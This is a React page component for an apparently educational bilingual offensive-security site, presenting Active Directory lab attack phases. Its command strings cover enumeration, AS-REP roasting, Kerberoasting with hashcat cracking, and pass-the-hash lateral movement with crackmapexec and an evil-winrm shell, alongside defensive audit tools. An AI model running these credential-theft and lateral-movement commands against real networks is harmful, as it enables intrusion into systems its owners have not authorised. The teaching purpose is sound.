import ToolPhasesPage, { type Phase } from "../components/ToolPhasesPage";
import { Network, KeyRound, Map, ShieldAlert } from "lucide-react";
import { AD } from "../components/phaseExplanations";

const PHASES: Phase[] = [
  {
    id: "enum", pt: "Enumeração AD", en: "AD enumeration",
    icon: Network, accent: "primary",
    items: [
      { tool: "bloodhound-ce", cmd: "bloodhound-python -u low -p Pass -d corp.local -c All -ns 10.0.0.10", pt: "Recolha de dados AD (versão Community Edition)", en: "AD data collection (Community Edition)", level: "intermedio", explain: AD.bloodhoundCe },
      { tool: "ldapsearch", cmd: "ldapsearch -x -H ldap://dc01 -b 'dc=corp,dc=local' '(objectClass=user)' sAMAccountName", pt: "Enumeração LDAP base", en: "Basic LDAP enumeration", level: "basico", explain: AD.ldap },
      { tool: "adexplorer", cmd: "# Sysinternals AdExplorer (freeware Microsoft)", pt: "Browser AD GUI — leitura segura", en: "GUI AD browser — safe read", level: "basico", explain: AD.adexplorer },
    ],
  },
  {
    id: "kerberos", pt: "Ataques a Kerberos (lab)", en: "Kerberos attacks (lab)",
    icon: KeyRound, accent: "accent",
    items: [
      { tool: "impacket-GetNPUsers", cmd: "GetNPUsers.py corp.local/ -no-pass -usersfile users.txt", pt: "AS-REP Roasting (utilizadores sem pré-auth)", en: "AS-REP Roasting (users without pre-auth)", level: "intermedio", explain: AD.asrep },
      { tool: "impacket-GetUserSPNs", cmd: "GetUserSPNs.py corp.local/low:Pass -request", pt: "Kerberoasting (extrai TGS de contas de serviço)", en: "Kerberoasting (extract TGS for service accounts)", level: "intermedio", explain: AD.kerberoast },
      { tool: "hashcat", cmd: "hashcat -m 13100 tgs.hash wordlist.txt", pt: "Quebra offline de TGS Kerberoast", en: "Offline cracking of Kerberoast TGS", level: "intermedio", explain: AD.hashcatAd },
    ],
  },
  {
    id: "lateral", pt: "Movimento lateral (lab)", en: "Lateral movement (lab)",
    icon: Map, accent: "accent",
    items: [
      { tool: "crackmapexec", cmd: "crackmapexec smb 10.0.0.0/24 -u user -H NThash", pt: "Pass-the-Hash em rede lab isolada", en: "Pass-the-Hash on isolated lab network", level: "avancado", explain: AD.cme },
      { tool: "evil-winrm", cmd: "evil-winrm -i 10.0.0.20 -u user -H NThash", pt: "Shell WinRM autenticado por hash", en: "WinRM shell authenticated by hash", level: "intermedio", explain: AD.evilWinrm },
    ],
  },
  {
    id: "defense", pt: "Defesa & visibilidade", en: "Defense & visibility",
    icon: ShieldAlert, accent: "primary",
    items: [
      { tool: "pingcastle", cmd: "PingCastle.exe --healthcheck --server dc01", pt: "Auditoria gratuita de postura AD", en: "Free AD posture audit", level: "basico", explain: AD.pingcastle },
      { tool: "purpleknight", cmd: "# Semperis PurpleKnight (freeware)", pt: "Detecção de indicadores de exposição AD", en: "AD exposure indicators detection", level: "basico", explain: AD.purpleknight },
    ],
  },
];

export default function AdAttacksPage() {
  return (
    <ToolPhasesPage
      toolKey="ad-attacks"
      eyebrow="OffSec · Active Directory"
      titlePt="Active Directory Attacks (Lab)"
      titleEn="Active Directory Attacks (Lab)"
      descriptionPt="Cenários AD em laboratório isolado: enumeração, AS-REP/Kerberoast, movimento lateral e auditoria defensiva. 100% open-source / freeware."
      descriptionEn="AD scenarios in isolated lab: enumeration, AS-REP/Kerberoast, lateral movement and defensive audit. 100% open-source / freeware."
      phases={PHASES}
    />
  );
}
